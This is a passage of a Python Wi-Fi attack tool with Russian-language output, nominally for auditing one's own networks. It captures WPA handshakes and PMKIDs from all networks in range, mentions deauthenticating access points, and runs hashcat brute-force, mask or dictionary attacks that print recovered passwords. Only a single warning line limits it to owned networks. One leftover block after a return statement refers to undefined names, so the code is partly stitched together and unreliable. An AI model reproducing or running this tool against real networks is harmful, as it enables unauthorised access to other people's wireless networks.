    print(f"{RED}Рукопожатий НЕТ.{RESET} Ловите ещё: режим capture или слушатель+deauth на свою точку.")
    return 1

def file_sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()

def cap_handshake_bssids(path):
    """Множество BSSID с рукопожатием/PMKID — та же таблица, что в --check."""
    watcher = CapWatcher(path)
    while watcher.poll():
        pass
    eapol = sum(watcher.counts.values())
    try:
        r = subprocess.run(["aircrack-ng", str(path)], capture_output=True, text=True,
                           stdin=subprocess.DEVNULL, timeout=120)
        nets = parse_aircrack_handshakes(r.stdout + r.stderr)
    except (OSError, subprocess.TimeoutExpired):
        nets = []
    if nets:
        hs = {n["bssid"].upper() for n in nets if n["handshakes"] or n["pmkid"]}
    else:
        hs = {b.upper() for b, c in watcher.counts.items() if c >= 2}
    return hs, eapol

def check_all_caps(folder):
    src = Path(folder)
    if not src.is_dir():
        print(f"{RED}Папка не найдена: {src}{RESET}")
        return 2
    dst = src / "true_cap"
    files = sorted(p for p in src.iterdir()
                   if p.is_file() and p.suffix.lower() in (".cap", ".pcap"))
    if not files:
        print(f"{YELLOW}В {src} нет .cap/.pcap файлов.{RESET}")
        return 1
    print(f"{BOLD}{PINK}Проверка {len(files)} файлов в {src}{RESET}\n")
    covered, chosen = set(), []
    dup = bad = 0
    for p in files:
        hs, eapol = cap_handshake_bssids(p)
        if not hs:
            bad += 1
            print(f" {DIM}{p.name}: нет рукопожатия (EAPOL x{eapol}){RESET}")
        elif hs <= covered:
            dup += 1
            print(f" {YELLOW}{p.name}: дубликат по BSSID ({', '.join(sorted(hs))}){RESET}")
        else:
            chosen.append(p)
            covered |= hs
            print(f" {GREEN}{p.name}: рукопожатие есть ({', '.join(sorted(hs))}){RESET}")
    if dst.exists():
        shutil.rmtree(dst)
    if chosen:
        dst.mkdir()
        for p in chosen:
            shutil.copy2(p, dst / p.name)
    print(f"\n{BOLD}Итог:{RESET} сохранено {len(chosen)}, дубликатов {dup}, без рукопожатий {bad}")
    print(f"{DIM}Папка: {dst}  (сетей с рукопожатием: {len(covered)}){RESET}")
    return 0 if chosen else 1

    def caps_in(d):
        return sorted(p for p in d.iterdir()
                      if p.is_file() and p.suffix.lower() in (".cap", ".pcap"))

    seen = {file_sha256(p): p.name for p in caps_in(dst)}
    files = caps_in(src)
    if not files:
        print(f"{YELLOW}В {src} нет .cap/.pcap файлов.{RESET}")
        return 1
    print(f"{BOLD}{PINK}Проверка {len(files)} файлов в {src}{RESET}\n")
    saved = dup = bad = 0
    for p in files:
        ok, eapol = cap_has_handshake(p)
        if not ok:
            bad += 1
            print(f" {DIM}{p.name}: нет рукопожатия (EAPOL x{eapol}){RESET}")
            continue
        digest = file_sha256(p)
        if digest in seen:
            dup += 1
            print(f" {YELLOW}{p.name}: дубликат ({seen[digest]}){RESET}")
            continue
        target = dst / p.name
        i = 1
        while target.exists():
            target = dst / f"{p.stem}_{i}{p.suffix}"
            i += 1
        shutil.copy2(p, target)
        seen[digest] = target.name
        saved += 1
        print(f" {GREEN}{p.name}: рукопожатие есть → {target.name}{RESET}")
    print(f"\n{BOLD}Итог:{RESET} сохранено {saved}, дубликатов {dup}, без рукопожатий {bad}")
    print(f"{DIM}Папка: {dst}{RESET}")
    return 0 if saved else 1

# ---------------- подбор пароля (hashcat) ----------------

def essid_from_hashline(line):
    parts = line.strip().split("*")
    if len(parts) >= 6 and parts[0] == "WPA":
        try:
            return bytes.fromhex(parts[5]).decode(errors="replace")
        except ValueError:
            pass
    return ""


def mask_len(mask):
    n, i = 0, 0
    while i < len(mask):
        i += 2 if mask[i] == "?" and i + 1 < len(mask) else 1
        n += 1
    return n


def build_hashcat_args(args, hashfile, outfile):
    hc = ["hashcat", "-m", "22000", str(hashfile),
          "-w", str(args.workload),
          "--status", "--status-timer", "5",
          "--session", "wifi_audit",
          "-o", str(outfile), "--outfile-format", "3"]
    if args.attack == "digits":
        lo, hi = sorted((max(1, args.min_len), max(1, args.max_len)))
        hc += ["-a", "3", "?d" * hi]
        if lo < hi:
            hc += ["--increment", "--increment-min", str(lo), "--increment-max", str(hi)]
    elif args.attack == "mask":
        hc += ["-a", "3", args.mask]
        for i in (1, 2, 3, 4):
            cs = getattr(args, f"charset{i}")
            if cs:
                hc += [f"-{i}", cs]
    else:
        hc += ["-a", "0", args.wordlist]
        if args.rules:
            hc += ["-r", args.rules]
    return hc


def crack_cap(paths, args):
    for p in paths:
        if not Path(p).is_file():
            print(f"{RED}Файл не найден: {p}{RESET}")
            return 2
    if args.attack == "digits":
        hi = max(args.min_len, args.max_len)
        if not 8 <= hi <= 63:
            print(f"{RED}WPA-пароль — 8..63 символа; указана длина до {hi}.{RESET}")
            return 2
    elif args.attack == "mask" and not 8 <= mask_len(args.mask) <= 63:
        print(f"{RED}WPA-пароль — 8..63 символа; маска даёт {mask_len(args.mask)}.{RESET}")
        return 2
    outdir = Path(args.out)
    outdir.mkdir(parents=True, exist_ok=True)
    if not os.access(outdir, os.W_OK):
        outdir = Path(tempfile.mkdtemp(prefix="wifi_crack_"))
        print(f"{YELLOW}{args.out} недоступен для записи (владелец root?) — результаты в {outdir}{RESET}")
    ts = int(time.time())
    hashfile = outdir / f"crack_{ts}.22000"
    # --all: годятся и неполные пары (M1M2 и т.п.), не только «лучшая»
    run(["hcxpcapngtool", "--all", "-o", str(hashfile)] + [str(p) for p in paths], timeout=300)
    lines = [l for l in hashfile.read_text().splitlines() if l.strip()] if hashfile.exists() else []
    if not lines:
        print(f"{RED}Нет пригодных хешей: в записях нет рукопожатий/PMKID (проверь --check).{RESET}")
        return 1
    print(f"{BOLD}{PINK}Подбор пароля (hashcat){RESET}: хешей {len(lines)}, "
          f"атака {args.attack}, нагрузка -w {args.workload}")
    if args.attack == "digits":
        lo, hi = sorted((max(1, args.min_len), max(1, args.max_len)))
        total = sum(10 ** n for n in range(lo, hi + 1))
        print(f" Маска: {'?d' * hi}  (цифры {lo}..{hi}, комбинаций: {total:_})".replace("_", " "))
    outfile = outdir / f"cracked_{ts}.txt"
    env = dict(os.environ)
    icd = "/run/opengl-driver/etc/OpenCL/vendors"
    if Path(icd).is_dir():
        env.setdefault("OCL_ICD_VENDORS", icd)
    try:
        r = subprocess.run(build_hashcat_args(args, hashfile, outfile), env=env)
    except KeyboardInterrupt:
        print(f"\n{YELLOW}Прервано. Продолжить: hashcat --session wifi_audit --restore{RESET}")
        return 2
    cracked = [l for l in outfile.read_text().splitlines() if l.strip()] if outfile.exists() else []
    if not cracked and r.returncode == 0:
        pot = Path.home() / ".local/share/hashcat/hashcat.potfile"
        if pot.exists():
            pots = pot.read_text(errors="replace").splitlines()
            cracked = [p for p in pots if any(p.startswith(l + ":") for l in lines)]
    if cracked:
        print(f"\n{GREEN}{BOLD}ПАРОЛЬ НАЙДЕН:{RESET}")
        for line in cracked:
            sep = line.find(":", line.rfind("*"))
            if sep < 0:
                continue
            essid = essid_from_hashline(line[:sep])
            print(f"  {essid or '<hidden>'}: {GREEN}{line[sep + 1:]}{RESET}")
        print(f"{DIM}Сохранено: {outfile}{RESET}")
        return 0
    if r.returncode == 1:
        print(f"\n{RED}Перебор исчерпан — пароль не найден.{RESET}")
        return 1
    print(f"\n{RED}hashcat завершился с кодом {r.returncode}.{RESET}")
    return 2


# ---------------- вход ----------------

def parse_args():
    p = argparse.ArgumentParser(description="Аудит собственных Wi-Fi сетей (aircrack-ng)")
    p.add_argument("--check", metavar="FILE", help="проверить .cap на рукопожатия и выйти (root не нужен)")
    p.add_argument("--check-all", metavar="DIR", nargs="?", const="captures",
                   help="проверить все .cap/.pcap в папке (по умолчанию captures) "
                        "и скопировать уникальные с рукопожатием в true_cap")
    p.add_argument("--crack", nargs="+", metavar="FILE",
                   help="подбор пароля по .cap (hashcat, root не нужен; можно несколько файлов)")
    p.add_argument("--attack", choices=["digits", "mask", "dict"], default="digits",
                   help="digits — цифры (дефолт 8), mask — своя маска, dict — словарь")
    p.add_argument("--min-len", type=int, default=8, help="digits: мин. длина (по умолчанию 8)")
    p.add_argument("--max-len", type=int, default=8, help="digits: макс. длина (по умолчанию 8)")
    p.add_argument("--mask", help="mask: маска hashcat, напр. '?u?l?l?l?d?d?d?d'")
    p.add_argument("--charset1", help="mask: свой набор символов ?1")
    p.add_argument("--charset2", help="mask: свой набор символов ?2")
    p.add_argument("--charset3", help="mask: свой набор символов ?3")
    p.add_argument("--charset4", help="mask: свой набор символов ?4")
    p.add_argument("--wordlist", help="dict: файл словаря")
    p.add_argument("--rules", help="dict: файл правил hashcat (-r)")
    p.add_argument("--workload", type=int, choices=[1, 2, 3, 4], default=4,
                   help="нагрузка устройства: 4 = максимум (по умолчанию)")
    p.add_argument("--iface", action="append",
                   help="Wi-Fi интерфейс; можно несколько раз (по умолчанию все найденные)")
    p.add_argument("--band", choices=["2.4", "5", "both"], help="диапазон")
    p.add_argument("--mode", choices=["scan", "capture"], help="scan — сканер, capture — все рукопожатия")
    p.add_argument("--bssid", help="фильтр: префикс BSSID")
    p.add_argument("--channel", type=int, help="фильтр: канал")
    p.add_argument("--essid", help="фильтр: подстрока имени (без учёта регистра)")
    p.add_argument("--min-power", type=int, help="фильтр: минимальный сигнал, dBm (например -60)")
    p.add_argument("--dwell", type=float, default=0.5,
                   help="стоянка на канале, с (взвешенный режим capture, по умолчанию 0.5)")
    p.add_argument("--uniform", action="store_true",
                   help="capture: равномерные прыжки airodump вместо взвешенного планирования")
    p.add_argument("--out", default="captures", help="каталог записей (по умолчанию captures)")
    return p.parse_args()


def main():
    args = parse_args()
    if args.check:
        sys.exit(check_cap(args.check))
    if args.check_all:
            sys.exit(check_all_caps(args.check_all))
    if args.crack:
        if args.attack == "mask" and not args.mask:
            sys.exit("--attack mask требует --mask")
        if args.attack == "dict" and not args.wordlist:
            sys.exit("--attack dict требует --wordlist")
        sys.exit(crack_cap(args.crack, args))
    if os.geteuid() != 0:
        print(f"{DIM}Нужен root — перезапуск через sudo…{RESET}")
        os.execvp("sudo", ["sudo", os.path.abspath(__file__)] + sys.argv[1:])
    if not sys.stdin.isatty():
        sys.exit("Нужен интерактивный терминал.")

    print(f"{BOLD}{PINK}=== Wi-Fi аудит ==={RESET}")
    print(f"{YELLOW}Только для СОБСТВЕННЫХ сетей. Deauth чужих точек незаконен.{RESET}\n")

    ifaces = args.iface or detect_wireless()
    if not ifaces:
        sys.exit("Wi-Fi интерфейс не найден.")
    print(f"{DIM}Wi-Fi интерфейсы: {', '.join(ifaces)}{RESET}")
    if len(ifaces) > 1:
        print(f"{DIM}В режиме capture все слушают разные каналы одновременно; "
              f"--iface — выбрать конкретные.{RESET}")

    ctxs = [Ctx(i, args.out) for i in ifaces]
    for ctx in ctxs:
        ctx.bands = phy_bands(ctx.iface)
    if args.band is None:
        print("Диапазон: 1 — 2.4 ГГц, 2 — 5 ГГц, 3 — оба")
        choice = ask("Выбор", "3")
        args.band = {"1": "2.4", "2": "5"}.get(choice, "both")
    need = {"2.4"} if args.band == "2.4" else {"5"} if args.band == "5" else set()
    for ctx in ctxs:
        if need and ctx.bands and not need <= ctx.bands:
            print(f"{YELLOW}Адаптер {ctx.iface} может не поддерживать диапазон {args.band} "
                  f"(видны: {', '.join(sorted(ctx.bands))}) — получит только свои каналы.{RESET}")

    if args.mode is None:
        print("Режим: 1 — сканер точек, 2 — слушать и писать все рукопожатия вокруг")
        args.mode = "capture" if ask("Выбор", "1") == "2" else "scan"

    ctxs[0].outdir.mkdir(parents=True, exist_ok=True)
    sudo_uid = os.environ.get("SUDO_UID")
    if sudo_uid:
        try:
            uid = int(sudo_uid)
            gid = int(os.environ.get("SUDO_GID", sudo_uid))
            os.chown(ctxs[0].outdir, uid, gid)
            for p in ctxs[0].outdir.iterdir():
                os.chown(p, uid, gid)
        except (OSError, ValueError):
            pass
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
    try:
        ready = setup_monitors(ctxs)
        if args.mode == "scan":
            if len(ctxs) > 1:
                print(f"{DIM}Сканер использует {ready[0].iface}; все адаптеры — в режиме capture.{RESET}")
            scan_mode(ready[0], args)
        else:
            capture_all_mode(ready, args)
    except RuntimeError as e:
        sys.stderr.write(f"{RED}Ошибка: {e}{RESET}\n")
    finally:
        print(f"\n{DIM}Восстановление интерфейсов…{RESET}")
        for ctx in ctxs:
            cleanup(ctx)
    print(f"{GREEN}Готово. Wi-Fi возвращён NetworkManager.{RESET}")


if __name__ == "__main__":
    main()
